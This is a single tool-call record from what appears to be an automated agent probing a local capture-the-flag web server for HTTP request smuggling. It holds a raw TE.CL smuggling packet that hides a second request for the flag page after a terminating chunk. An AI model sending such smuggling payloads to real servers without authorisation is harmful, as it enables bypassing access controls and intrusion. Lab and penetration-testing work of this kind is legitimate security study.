# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: TE.CL走私payload测试chunked终止后嵌入请求

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, 观察是否产生额外响应或状态码差异","directly_call_identifier":"te_cl_smuggling_probe","directly_call_tool_name":"send_http_request_packet","directly_call_tool_params":{"context-line":5,"https":"no","packet":"POST /post.php?id=EternalBlue HTTP/1.1\r\nHost: 127.0.0.1:32798\r\nTransfer-Encoding: chunked\r\nConnection: keep-alive\r\n\r\n0\r\n\r\nGET /post.php?id=flag HTTP/1.1\r\nHost: 127.0.0.1:32798\r\n\r\n","redirect-times":0,"timeout-seconds":10},"human_readable_thought":"TE.CL走私payload测试chunked终止后嵌入请求","next_movements":[{"id":"smuggling_cl_te_both","op":"done"},{"id":"smuggling_cl_te","op":"doing"}],"server_name":"127.0.0.1:32798"}
```

